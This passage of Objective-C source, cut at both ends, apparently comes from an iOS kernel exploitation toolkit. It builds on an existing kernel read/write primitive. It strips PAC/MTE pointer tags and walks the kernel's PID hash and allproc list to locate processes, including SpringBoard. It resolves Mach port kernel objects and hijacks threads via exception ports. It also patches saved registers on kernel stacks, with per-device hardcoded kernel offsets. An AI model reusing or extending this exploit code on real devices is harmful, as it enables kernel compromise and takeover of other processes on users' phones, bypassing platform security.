     * read then faulted at that signed address.  That was a device without
     * MTE, where the top byte is PAC.  On MTE devices the tag nibble is part
     * of the address and is kept (RCRestoreMTETag). */
    uint64_t canonical = RCCanonicalize(raw);
    if (!RCIsKernelPointer(canonical)) return 0;
    return RCRestoreMTETag(raw, canonical);
}

BOOL RCDuoWorkerIsKernelPointer(uint64_t value) {
    return RCIsKernelPointer(value);
}

uint64_t RCDuoWorkerCanonicalizePointer(uint64_t raw) {
    return RCPointerForAccess(raw);
}

static uint64_t RCDecodeSMRPointer(uint64_t raw) {
    uint64_t mask = RCVAMask();
    uint64_t sign = RCVASign();
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~0x3fffULL & ~sign) | sign;
    } else {
        value &= ~0x1fULL;
        /* Unencoded form: the raw value is a plain heap pointer, so it
         * carries the MTE tag like any other. */
        return RCRestoreMTETag(raw, RCCanonicalize(value));
    }
    uint64_t canonical = RCCanonicalize(value);
    return canonical;
}

static BOOL RCReadPointer(uint64_t address, uint64_t *value,
                          NSError **error, NSString *label) {
    uint64_t raw = 0;
    if (!RCRead64(address, &raw, error, label)) return NO;
    uint64_t resolved = RCPointerForAccess(raw);
    if (!RCIsKernelPointer(resolved)) {
        if (error) *error = RCError(20, [NSString stringWithFormat:
            @"%@ contained invalid pointer 0x%016llx", label, raw]);
        return NO;
    }
    *value = resolved;
    return YES;
}

/*
 * thread_ro points at an allocated array of exception_action objects. XNU
 * keeps that array for the thread's lifetime, even after a null-port update.
 * Each selected mask bit chooses one entry. The exact kernel resolver supplies
 * the entry size in bytes, and the first 8-byte field is the signed port
 * pointer. A cleared entry has a raw zero port. Preserve a 42-bit allocation
 * tag on the array address when the socket worker reads those fields.
 */
static BOOL RCExceptionActionPortsAreClear(
    uint64_t rawActions, exception_mask_t masks, uint32_t actionSize,
    BOOL *portsClear, NSError **error, NSString *label) {
    if (!portsClear) {
        if (error) *error = RCError(170,
            @"missing exception-action state output");
        return NO;
    }
    *portsClear = NO;
    if (rawActions == 0) {
        *portsClear = YES;
        return YES;
    }
    uint64_t actions = RCPointerForAccess(rawActions);
    if (!RCIsKernelPointer(actions) || actionSize < sizeof(uint64_t) ||
        actionSize > 0x80 || (actionSize & 7u)) {
        if (error) *error = RCError(170, [NSString stringWithFormat:
            @"%@ has an invalid action array or entry size", label]);
        return NO;
    }
    for (unsigned type = 1; type < 32; ++type) {
        if (!(masks & (UINT32_C(1) << type))) continue;
        uint64_t port = 0;
        uint64_t offset = (uint64_t)type * actionSize;
        uint64_t address = 0;
        if (__builtin_add_overflow(actions, offset, &address) ||
            !RCRead64(address, &port, error,
                      [NSString stringWithFormat:
                          @"%@ action[%u] port", label, type])) {
            if (error && !*error) *error = RCError(170,
                @"exception-action address overflow");
            return NO;
        }
        if (port != 0) return YES;
    }
    *portsClear = YES;
    return YES;
}

/*
 * A13 / 24B156 TRO slot.  The working A13 legacy RemoteCall walks the blocked
 * syscall thread's saved frame chain for the lck_mtx_lock return address and
 * patches the spilled X27 at fp-0x48.  The 24B156 legacy source also records
 * that X27 is saved at kstack+0x40; accept that only if it still equals the
 * expected dummy TRO.  Do not use the H18 savedSP+0x128 slot on A13.
 */
static uint64_t RCDuoA13TROSlot(uint64_t kstack, uint64_t slide,
                                uint64_t expectedTro) {
    if (KRWDuoRemoteCallCurrentTarget() !=
            KRWDuoRemoteCallTarget24B156A13 ||
        !RCIsKernelPointer(kstack)) return 0;
    uint64_t fpRaw = 0, spRaw = 0;
    if (!RCRead64(kstack + 0x50, &fpRaw, NULL, @"A13 TRO fp") ||
        !RCRead64(kstack + 0x60, &spRaw, NULL, @"A13 TRO sp")) return 0;
    uint64_t fp = RCPointerForAccess(fpRaw);
    uint64_t sp = RCPointerForAccess(spRaw);
    if (RCIsKernelPointer(fp) && RCIsKernelPointer(sp) &&
        fp > sp && fp < kstack) {
        uint64_t wantLr = 0xfffffff00a20938cULL + slide;
        for (int i = 0; i < 20; ++i) {
            if (!RCIsKernelPointer(fp) || fp <= sp || fp >= kstack) break;
            uint64_t prevRaw = 0, lrRaw = 0;
            if (!RCRead64(fp, &prevRaw, NULL, @"A13 TRO frame fp") ||
                !RCRead64(fp + 8, &lrRaw, NULL, @"A13 TRO frame lr")) break;
            uint64_t prev = RCPointerForAccess(prevRaw);
            uint64_t lr = RCPointerForAccess(lrRaw);
            if (lr == wantLr) return fp - 0x48;
            if (prev == fp) break;
            fp = prev;
        }
    }
    uint64_t saved = 0;
    if (RCRead64(kstack + 0x40, &saved, NULL, @"A13 TRO saved X27") &&
        expectedTro != 0 && RCPointerForAccess(saved) == expectedTro) {
        return kstack + 0x40;
    }
    return 0;
}

static uint32_t RCPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static krw_log_block_t gRCProcFindLogger;

/*
 * iPhone16,2 / 24A446 does not store the task pointer directly in struct
 * proc.  It follows the xnu-8792/modern layout: p_proc_ro at 0x18, and
 * proc_ro->pr_task at +0x8.  proc and task are adjacent allocations, so the
 * difference is proc_struct_size and can be reused as the direct
 * proc + proc_task form the rest of the RemoteCall code uses.
 */
static void RCDeriveProcTaskOffset(uint64_t proc) {
    /* iPhone14,2 (Terminus PR #22), iPhone15,4 (PR #51), the iPhone 14 Pro
     * models and the A14/H13 row also ship proc_task = 0. */
    KRWDuoRemoteCallTarget target = KRWDuoRemoteCallCurrentTarget();
    if ((/* FULL-MATRIX-PT begin */
             target != KRWDuoRemoteCallTarget24A435iPad13_1 &&
             target != KRWDuoRemoteCallTarget24A435iPad13_10 &&
             target != KRWDuoRemoteCallTarget24A435iPad13_16 &&
             target != KRWDuoRemoteCallTarget24A435iPad13_18 &&
             target != KRWDuoRemoteCallTarget24A435iPad14_1 &&
             target != KRWDuoRemoteCallTarget24A435iPad14_10 &&
             target != KRWDuoRemoteCallTarget24A435iPad14_3 &&
             target != KRWDuoRemoteCallTarget24A435iPad15_3 &&
             target != KRWDuoRemoteCallTarget24A435iPad15_7 &&
             target != KRWDuoRemoteCallTarget24A435iPad15_8 &&
             target != KRWDuoRemoteCallTarget24B115iPad13_1 &&
             target != KRWDuoRemoteCallTarget24B115iPad13_10 &&
             target != KRWDuoRemoteCallTarget24B115iPad13_16 &&
             target != KRWDuoRemoteCallTarget24B115iPad13_18 &&
             target != KRWDuoRemoteCallTarget24B115iPad14_1 &&
             target != KRWDuoRemoteCallTarget24B115iPad14_10 &&
             target != KRWDuoRemoteCallTarget24B115iPad14_3 &&
             target != KRWDuoRemoteCallTarget24B115iPad15_3 &&
             target != KRWDuoRemoteCallTarget24B115iPad15_7 &&
             target != KRWDuoRemoteCallTarget24B115iPad15_8 &&
             target != KRWDuoRemoteCallTarget24B115iPhone13_1 &&
             target != KRWDuoRemoteCallTarget24B115iPhone14_2 &&
             target != KRWDuoRemoteCallTarget24B115iPhone14_6 &&
             target != KRWDuoRemoteCallTarget24B115iPhone14_7 &&
             target != KRWDuoRemoteCallTarget24B115iPhone15_2 &&
             target != KRWDuoRemoteCallTarget24B115iPhone15_4 &&
             /* FULL-MATRIX-PT end */
             target != KRWDuoRemoteCallTarget24A446H18Phone16 &&
         target != KRWDuoRemoteCallTarget24A446H18Phone14 &&
         target != KRWDuoRemoteCallTarget24A446Phone15 &&
         target != KRWDuoRemoteCallTarget24A446Phone14Pro &&
         target != KRWDuoRemoteCallTarget24A446H13Phone13_3) ||
        TerminusResolvedProcTaskOffset != 0 || !RCIsKernelPointer(proc)) {
        return;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t ro = 0, task = 0;
    NSError *roError = nil;
    if (!RCReadPointer(proc + o->proc_ro, &ro, &roError, @"proc.p_proc_ro") ||
        !RCIsKernelPointer(ro)) {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND proc_task_derive ro_failed proc=0x%016llx ro=0x%016llx err=%@",
              (unsigned long long)proc, (unsigned long long)ro,
              roError.localizedDescription ?: @"?");
        return;
    }
    NSError *taskError = nil;
    if (!RCReadPointer(ro + 0x8, &task, &taskError, @"proc_ro.pr_task") ||
        !RCIsKernelPointer(task) || task <= proc || task - proc > 0x10000) {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND proc_task_derive task_failed proc=0x%016llx ro=0x%016llx task=0x%016llx err=%@",
              (unsigned long long)proc, (unsigned long long)ro,
              (unsigned long long)task,
              taskError.localizedDescription ?: @"?");
        return;
    }
    TerminusResolvedProcTaskOffset = (uint32_t)(task - proc);
    (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND proc_task_offset=0x%x proc=0x%016llx ro=0x%016llx task=0x%016llx",
          TerminusResolvedProcTaskOffset, (unsigned long long)proc,
          (unsigned long long)ro, (unsigned long long)task);
}

/*
 * The target thread_ro task field is validated against the live task.  This
 * keeps the iPhone16,2 / 24A446 layout adapting without a hardcoded field.
 */
static void RCDiscoverThreadROTaskOffset(uint64_t tro, uint64_t task) {
    if (!RCIsKernelPointer(tro)) return;
    for (uint32_t off = 0x10; off <= 0x40; off += 8) {
        uint64_t v = 0;
        NSError *e = nil;
        if (!RCRead64(tro + off, &v, &e, @"thread_ro task scan")) continue;
        RCLog(gRCProcFindLogger,
              @"RC DUO THREADS tro_field off=0x%x value=0x%016llx",
              off, (unsigned long long)v);
        if (v == task) {
            TerminusResolvedThreadROTaskOffset = off;
            (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
            RCLog(gRCProcFindLogger,
                  @"RC DUO THREADS tro_task_offset=0x%x tro=0x%016llx task=0x%016llx",
                  off, (unsigned long long)tro, (unsigned long long)task);
            return;
        }
    }
    RCLog(gRCProcFindLogger,
          @"RC DUO THREADS tro_task_offset_not_found tro=0x%016llx task=0x%016llx",
          (unsigned long long)tro, (unsigned long long)task);
}

static BOOL RCResolveProcByPID(pid_t wanted, uint64_t slide,
                               uint64_t *procOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    /* iPhone12,3 / 24B156 has no verified smr_hash descriptor.  Its
     * allproc static address is known, so use the allproc walk directly. */
    if (o->pid_hash_descriptor == 0) goto allproc;
    /* 24A446 pid hash path: the exact kernelcache hashes p_pid at
     * proc+0x60 with the same 0x7feb352d/0x846ca68b mixer, reads the
     * smr_hash descriptor at 0xb3a4208, and links buckets through
     * proc+0xa0 (so the smrq_slink is p_hash at +0xa0).  The allproc
     * fallback below stays as a fallback only. */
    static uint64_t cachedSlide;
    static uint64_t cachedDescriptor;
    uint64_t descriptor = 0;
    if (cachedSlide == slide && cachedDescriptor != 0) {
        descriptor = cachedDescriptor;
    } else {
        if (!RCRead64(o->pid_hash_descriptor + slide, &descriptor, error,
                      @"PID hash descriptor")) return NO;
        cachedDescriptor = descriptor;
        cachedSlide = slide;
    }

    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        if (error) *error = RCError(21, @"invalid PID hash shift");
        return NO;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        if (error) *error = RCError(22, @"invalid PID hash mask");
        return NO;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash0 wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index);
    /* index+5>mask used to reject buckets near the end of the table even
     * though index<=mask is the only real bound.  On a fresh boot the hash
     * can land in the last 5 buckets; reject only out-of-range indices. */
    if (!RCIsKernelPointer(table) || index > mask) {
        if (error) *error = RCError(23, @"unsafe PID hash bucket");
        return NO;
    }

    uint64_t bucketAddr = table + index * sizeof(uint64_t);
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx bucket=0x%016llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index, (unsigned long long)bucketAddr);
    uint64_t rawLink = 0;
    if (!RCRead64(bucketAddr, &rawLink, error,
                  @"PID hash bucket")) return NO;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(rawLink);
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND pid_hash_chain wanted=%d chain=%u raw=0x%016llx link=0x%016llx",
              wanted, chain, (unsigned long long)rawLink,
              (unsigned long long)link);
        if (!RCIsKernelPointer(link) || link < o->proc_pid_hash_link) break;
        uint64_t proc = link - o->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            RCDeriveProcTaskOffset(proc);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND pid_hash_hit wanted=%d proc=0x%016llx link=0x%016llx chain=%u",
                  wanted, (unsigned long long)proc, (unsigned long long)link,
                  chain);
            *procOut = proc;
            return YES;
        }
        if (!RCRead64(link, &rawLink, error, @"PID hash next")) return NO;
    }
    /* The runtime-verified allproc walk. */
allproc:
    {
        NSError *fallbackError = nil;
        uint64_t raw = 0;
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND wanted=%d slide=0x%016llx allproc=0x%016llx",
              wanted, (unsigned long long)slide,
              (unsigned long long)(o->allproc + slide));
        if (RCRead64(o->allproc + slide, &raw, &fallbackError,
                     @"allproc head")) {
            uint64_t proc = RCPointerForAccess(raw);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND allproc_head=0x%016llx proc=0x%016llx",
                  (unsigned long long)raw, (unsigned long long)proc);
            if (RCIsKernelPointer(proc)) {
                RCDeriveProcTaskOffset(proc);
            }
            for (unsigned index = 0; index < 4096 &&
                 RCIsKernelPointer(proc); ++index) {
                uint32_t pid = UINT32_MAX;
                NSError *pidError = nil;
                if (!RCRead32(proc + o->proc_pid, &pid, &pidError,
                              @"allproc proc pid")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND pid_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          pidError.localizedDescription ?: @"?");
                    break;
                }
                if (pid == (uint32_t)wanted) {
                    *procOut = proc;
                    if (error) *error = nil;
                    return YES;
                }
                NSError *nextError = nil;
                if (!RCRead64(proc + o->proc_list_next, &raw, &nextError,
                              @"allproc next")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          nextError.localizedDescription ?: @"?");
                    break;
                }
                uint64_t next = RCPointerForAccess(raw);
                if (!raw || next == proc || !RCIsKernelPointer(next)) {
                    break;
                }
                proc = next;
            }
        } else {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND head_read_failed slide=0x%016llx allproc=0x%016llx err=%@",
                  (unsigned long long)slide,
                  (unsigned long long)(o->allproc + slide),
                  fallbackError.localizedDescription ?: @"?");
        }
    }

    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"PID %d was absent from its kernel hash bucket", wanted]);
    return NO;
}

/* A13 has no verified PID hash descriptor, so both the self and target PID
 * lookups used to walk allproc separately (22s + 59s in the measured run).
 * Resolve both in one list walk; the target-session p_comm check still rejects
 * a stale hint. Returns YES only when both PIDs were found, but writes each
 * proc as soon as it is seen so the caller can fall back to the name walk. */
static BOOL RCResolveProcPairByPID(pid_t firstPID, pid_t secondPID,
                                   uint64_t slide,
                                   uint64_t *firstProcOut,
                                   uint64_t *secondProcOut,
                                   NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (firstProcOut) *firstProcOut = 0;
    if (secondProcOut) *secondProcOut = 0;
    if (!firstProcOut || !secondProcOut || firstPID <= 1 || secondPID <= 1) {
        return NO;
    }
    if (o->pid_hash_descriptor != 0) return NO;

    NSError *fallbackError = nil;
    uint64_t raw = 0;
    if (!RCRead64(o->allproc + slide, &raw, &fallbackError,
                  @"allproc head")) {
        if (error) *error = fallbackError;
        return NO;
    }
    uint64_t proc = RCPointerForAccess(raw);
    if (!RCIsKernelPointer(proc)) {
        if (error) *error = RCError(25, @"allproc head is not a kernel pointer");
        return NO;
    }
    RCDeriveProcTaskOffset(proc);
    BOOL firstFound = NO, secondFound = NO;
    unsigned index = 0;
    for (; index < 4096 && RCIsKernelPointer(proc); ++index) {
        uint32_t pid = UINT32_MAX;
        NSError *pidError = nil;
        if (!RCRead32(proc + o->proc_pid, &pid, &pidError,
                      @"allproc pair proc pid")) {
            break;
        }
        if (!firstFound && pid == (uint32_t)firstPID) {
            *firstProcOut = proc;
            firstFound = YES;
        }
        if (!secondFound && pid == (uint32_t)secondPID) {
            *secondProcOut = proc;
            secondFound = YES;
        }
        if (firstFound && secondFound) {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND pair first=%d second=%d walked=%u",
                  (int)firstPID, (int)secondPID, index + 1);
            return YES;
        }
        NSError *nextError = nil;
        if (!RCRead64(proc + o->proc_list_next, &raw, &nextError,
                      @"allproc pair next")) {
            break;
        }
        uint64_t next = RCPointerForAccess(raw);
        if (!raw || next == proc || !RCIsKernelPointer(next)) break;
        proc = next;
    }
    if (error) *error = RCError(26, [NSString stringWithFormat:
        @"allproc pair first=%d second=%d not found after %u",
        (int)firstPID, (int)secondPID, index]);
    return NO;
}

/* Walks p_list.le_next from `start` looking for p_comm == wanted.  Returns
 * YES when found; *walked says how many procs were visited.  A read error
 * stops the walk and is reported through `error`. */
static BOOL RCWalkProcListForName(const char *wanted, uint64_t start,
                                  uint64_t *procOut, pid_t *pidOut,
                                  unsigned *walked, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t raw = 0;
    uint64_t proc = start;
    unsigned index = 0;
    for (; index < 4096 && RCIsKernelPointer(proc); ++index) {
        char name[17] = {0};
        uint32_t pid = 0;
        if (!RCRead(proc + o->proc_name, name, sizeof(name) - 1, error,
                    @"proc.p_comm") ||
            !RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            break;
        }
        if (strncmp(name, wanted, sizeof(name) - 1) == 0) {
            *procOut = proc;
            if (pidOut) *pidOut = (pid_t)pid;
            if (walked) *walked = index + 1;
            return YES;
        }
        if (!RCRead64(proc + o->proc_list_next, &raw, error,
                      @"proc.p_list.le_next")) break;
        if (!raw) { ++index; break; }
        uint64_t next = RCPointerForAccess(raw);
        if (next == proc) { ++index; break; }
        proc = next;
    }
    if (walked) *walked = index;
    return NO;
}

/* By-name lookup.  allproc is LIST_INSERT_HEAD, so every process older than
 * Terminus -- SpringBoard included -- is reachable through le_next from our
 * own proc, which the verified PID hash already resolved.  Walk from there
 * first: it needs neither the allproc static address (inferred, not
 * verified, on some targets such as iPhone16,2 / 24A446) nor its head read.
 * The allproc walk stays as the fallback. */
static BOOL RCResolveProcByName(const char *wanted, uint64_t slide,
                                uint64_t selfProc,
                                uint64_t *procOut, pid_t *pidOut,
                                NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (!wanted || !*wanted) return NO;
    unsigned selfWalked = 0, allprocWalked = 0;
    NSError *selfError = nil, *allprocError = nil;
    if (selfProc &&
        RCWalkProcListForName(wanted, selfProc, procOut, pidOut,
                              &selfWalked, &selfError)) {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND name=%s via=self walked=%u",
              wanted, selfWalked);
        if (error) *error = nil;
        return YES;
    }
    uint64_t raw = 0;
    if (o->allproc &&
        RCRead64(o->allproc + slide, &raw, &allprocError,
                 @"allproc.lh_first")) {
        uint64_t head = RCPointerForAccess(raw);
        if (RCWalkProcListForName(wanted, head, procOut, pidOut,
                                  &allprocWalked, &allprocError)) {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND name=%s via=allproc walked=%u",
                  wanted, allprocWalked);
            if (error) *error = nil;
            return YES;
        }
    }
    NSString *detail = [NSString stringWithFormat:
        @"walked %u from self, %u from allproc 0x%016llx; p_comm +0x%x%@%@",
        selfWalked, allprocWalked,
        (unsigned long long)(o->allproc ? o->allproc + slide : 0),
        o->proc_name,
        selfError ? [@"; self: " stringByAppendingString:
                        selfError.localizedDescription ?: @"?"] : @"",
        allprocError ? [@"; allproc: " stringByAppendingString:
                           allprocError.localizedDescription ?: @"?"] : @""];
    RCLog(gRCProcFindLogger, @"RC DUO PROC-FIND name=%s not_found %@",
          wanted, detail);
    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"process %s was absent from allproc (%@)", wanted, detail]);
    return NO;
}

void krw_duo_set_target_pid_hint(pid_t pid) {
    atomic_store_explicit(&gRCTargetPIDHint, pid > 1 ? pid : 0,
                          memory_order_relaxed);
}

static pid_t RCTargetPIDFromArguments(void) {
    gRCTargetPIDFromHint = NO;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-pid"];
    if (index != NSNotFound && index + 1 < arguments.count) {
        NSInteger value = arguments[index + 1].integerValue;
        return value > 1 && value <= INT32_MAX ? (pid_t)value : -1;
    }
    pid_t hint = atomic_load_explicit(&gRCTargetPIDHint,
                                      memory_order_relaxed);
    if (hint > 1) {
        gRCTargetPIDFromHint = YES;
        return hint;
    }
    return -1;
}

static BOOL RCTargetPIDWasHinted(void) {
    return gRCTargetPIDFromHint;
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name,
                                 uint64_t *threadOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0;
    if (!RCReadPointer(selfTask + o->task_itk_space, &space, error,
                       @"task.itk_space")) return NO;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint64_t port = 0;
    if (!RCReadPointer(entry + o->ipc_entry_object, &port, error,
                       @"ipc_entry.ie_object")) return NO;
    uint64_t rawKobject = 0;
    if (!RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t thread = RCPointerForAccess(rawKobject);
    if (!RCIsKernelPointer(thread)) {
        if (error) *error = RCError(29, @"invalid thread kobject");
        return NO;
    }
    *threadOut = thread;
    return YES;
}

static mach_port_t RCCreateExceptionPort(NSError **error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0,
                                           &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:
            @"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port)) mach_port_destroy(mach_task_self(), port);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage *message,
                            mach_msg_timeout_t timeout, NSError **error,
                            NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head,
        options, 0, sizeof(*message), port, timeout,
        MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(31, [NSString stringWithFormat:
        @"%@ exception wait failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCReplyException(RCDuoExceptionMessage *message,
                             const RCDuoThreadState *state,
                             NSError **error, NSString *label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(32, [NSString stringWithFormat:
        @"%@ exception reply failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCWaitDefaultException(mach_port_t port,
                                   RCDuoDefaultExceptionMessage *message,
                                   mach_msg_timeout_t timeout,
                                   NSError **error, NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head, options, 0,
        sizeof(*message), port, timeout, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(91, [NSString stringWithFormat:
            @"%@ default exception wait failed: 0x%x", label, kr]);
        return NO;
    }
    BOOL valid = (message->head.msgh_bits & MACH_MSGH_BITS_COMPLEX) != 0 &&
        message->body.msgh_descriptor_count == 2 &&
        message->thread.type == MACH_MSG_PORT_DESCRIPTOR &&
        message->task.type == MACH_MSG_PORT_DESCRIPTOR &&
        MACH_PORT_VALID(message->thread.name) &&
        MACH_PORT_VALID(message->task.name) &&
        message->codeCount <= 2;
    if (!valid) {
        if (error) *error = RCError(92, [NSString stringWithFormat:
            @"%@ malformed default exception message id=%d size=%u descriptors=%u codes=%u",
            label, message->head.msgh_id, message->head.msgh_size,
            message->body.msgh_descriptor_count, message->codeCount]);
        return NO;
    }
    return YES;
}

static BOOL RCReplyDefaultException(RCDuoDefaultExceptionMessage *message,
                                    kern_return_t result,
                                    NSError **error, NSString *label) {
    RCDuoDefaultExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.retCode = result;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(93, [NSString stringWithFormat:
        @"%@ default exception reply failed: 0x%x", label, kr]);
    return NO;
}

static void RCReleaseDefaultExceptionRights(
    RCDuoDefaultExceptionMessage *message) {
    if (MACH_PORT_VALID(message->thread.name)) {
        mach_port_deallocate(mach_task_self(), message->thread.name);
        message->thread.name = MACH_PORT_NULL;
    }
    if (MACH_PORT_VALID(message->task.name)) {
        mach_port_deallocate(mach_task_self(), message->task.name);
        message->task.name = MACH_PORT_NULL;
    }
}

static BOOL RCReadSavedStateSparse(uint64_t kernelThread,
                                   uint64_t *savedStateAddress,
                                   RCDuoSavedStateHead *head,
                                   RCDuoSavedStateTail *tail,
                                   NSError **error, NSString *label) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t address = 0;
    if (!RCReadPointer(kernelThread + o->thread_machine_user_state,
                       &address, error,
                       [label stringByAppendingString:@" pointer"]) ||
        !RCRead(address, head, sizeof(*head), error,
                [label stringByAppendingString:@" head"]) ||
        !RCRead(address + offsetof(RCDuoSavedState64, x[28]),
                tail, sizeof(*tail), error,
                [label stringByAppendingString:@" tail"])) {
        return NO;
    }
    if (head->flavor != 0x15) {
        if (error) *error = RCError(94, [NSString stringWithFormat:
            @"%@ had saved-state flavor 0x%x at 0x%016llx",
            label, head->flavor, address]);
        return NO;
    }
    *savedStateAddress = address;
    return YES;
}

static BOOL RCSparseSavedStateMatchesThreadState(
    const RCDuoSavedStateHead *head,
    const RCDuoSavedStateTail *tail,
    const RCDuoThreadState *threadState) {
    /* machine_thread_get_state exports authenticated pointer fields, while
     * the in-kernel ARM_SAVED_STATE64 keeps their canonical user VAs. */
    return head->x0 == threadState->x[0] &&
        tail->x28 == threadState->x[28] &&
        tail->fp == (threadState->fp & kDuoUserVAMask) &&
        tail->lr == (threadState->lr & kDuoUserVAMask) &&
        tail->sp == (threadState->sp & kDuoUserVAMask) &&
        tail->pc == (threadState->pc & kDuoUserVAMask) &&
        tail->cpsr == threadState->cpsr;
}

static BOOL RCWriteSavedStateWord(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    BOOL wrote = NO;
    if (gRCDuoWorkerIO) {
        NSError *workerError = nil;
        wrote = RCDuoWorkerIOWrite(gRCDuoWorkerIO, address,
                                   &value, sizeof(value),
                                   &workerError);
        if (!wrote && error) *error = RCError(95,
            [NSString stringWithFormat:
